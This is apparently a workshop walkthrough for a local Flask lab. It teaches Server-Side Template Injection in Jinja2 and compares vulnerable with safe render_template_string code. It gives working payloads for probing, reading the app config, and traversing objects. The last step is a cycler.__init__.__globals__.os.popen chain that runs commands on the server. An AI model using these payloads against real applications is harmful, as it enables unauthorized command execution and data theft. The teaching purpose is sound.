# SSTI Playground — Walkthrough

In this demo, we will explore Server-Side Template Injection (SSTI) in a Flask application using Jinja2, from detecting template evaluation to understanding server-side command execution.

Follow the [setup instructions](README.md) and open [http://127.0.0.1:1338](http://127.0.0.1:1338).

> [!WARNING]
> Perform this demo only in the provided isolated workshop environment. Docker is recommended.

## Part 1 — Understanding SSTI

### 1. Detect template injection

Enter the following expression and click **Submit (Vulnerable)**.

```jinja2
{{7*7}}
```

Expected output:

```text
Hello 49
```

Submit the same input using **Submit (Safe)**.

```text
Hello {{7*7}}
```

In the first case, the expression is evaluated. In the second case, our input is treated as data.

Open `app.py` and compare the two implementations.

**Vulnerable implementation:**

```python
output = render_template_string(f"Hello {source}")
```

**Safe implementation:**

```python
output = render_template_string("Hello {{ name }}", name=source)
```

The vulnerability occurs because our input becomes part of the template source rather than being passed as a variable.

> [!NOTE]
> For the remaining steps, use **Submit (Vulnerable)** and submit each expression separately.

### 2. Identify the template engine

The result `49` confirms evaluation in our lab, but does not uniquely identify the template engine. Test a filter supported by Jinja2.

```jinja2
{{ "hello" | upper }}
```

Expected output:

```text
Hello HELLO
```

This behavior is consistent with Jinja2. We can confirm which engine the application uses by inspecting `app.py` and `requirements.txt`.

### 3. Explore accessible data

Flask makes additional objects available in the template context. Access the current request method:

```jinja2
{{ request.method }}
```

```text
Hello POST
```

Inspect the application configuration:

```jinja2
{{ config }}
```

Locate the `WORKSHOP_MESSAGE` entry and retrieve its value:

```jinja2
{{ config['WORKSHOP_MESSAGE'] }}
```

```text
Hello You found the Flask configuration!
```

We have now progressed from evaluating a simple expression to accessing application information.

## Part 2 — Exploiting Python Templates

### 4. Interact with Python objects

Jinja2 can access attributes and invoke methods on accessible Python objects. Start with a string:

```jinja2
{{ "hello" }}
```

```text
Hello hello
```

Call one of its methods:

```jinja2
{{ "hello".upper() }}
```

```text
Hello HELLO
```

Access the class of the string using `__class__`:

```jinja2
{{ "hello".__class__ }}
```

```text
Hello <class 'str'>
```

Inspect its method resolution order using `__mro__`:

```jinja2
{{ "hello".__class__.__mro__ }}
```

```text
Hello (<class 'str'>, <class 'object'>)
```

By chaining attribute accesses, we can navigate from one Python object to another. This is known as **object traversal**.

### 5. Explore Jinja2 built-in globals

Jinja2 provides globally accessible Python objects without the developer having to explicitly pass them to the template.

Submit each expression separately:

```jinja2
{{ cycler }}
{{ joiner }}
{{ namespace }}
{{ lipsum }}
```

| Global | Python type |
| --- | --- |
| `cycler` | Class |
| `joiner` | Class |
| `namespace` | Class |
| `lipsum` | Function |

For the remaining demonstration, we will focus on `cycler`.

### 6. Access the module global namespace

Since `cycler` is already a class, we can access its initializer directly without using `__class__` or creating an instance.

```jinja2
{{ cycler.__init__ }}
```

Example output:

```text
Hello <function Cycler.__init__ at 0x...>
```

Python-defined functions expose the `__globals__` attribute, which references the global namespace of the module in which the function was defined.

```jinja2
{{ cycler.__init__.__globals__ }}
```

Inspect the returned dictionary. It contains module-level variables, functions, classes and imported modules from `jinja2.utils`.

### 7. From SSTI to command execution

So far, we have used SSTI to access application data and traverse Python objects. Now, we will demonstrate how the same vulnerability can lead to server-side command execution.

```jinja2
{{ cycler.__init__.__globals__.os.popen('id').read() }}
```

Example output:

```text
Hello uid=10001(workshop) gid=10001(workshop) groups=10001(workshop)
```

The command executes on the server with the privileges of the operating system user running the Flask application.

## Conclusion

We followed the same SSTI exploitation path introduced in the presentation:

```text
Identify injection point
        ↓
Confirm template evaluation
        ↓
Identify the template engine
        ↓
Explore accessible data
        ↓
Explore and traverse objects
        ↓
Achieve server-side command execution, where possible
```

Throughout the demo, the root cause remained the same: user-controlled input was interpreted as template source instead of being treated as data.
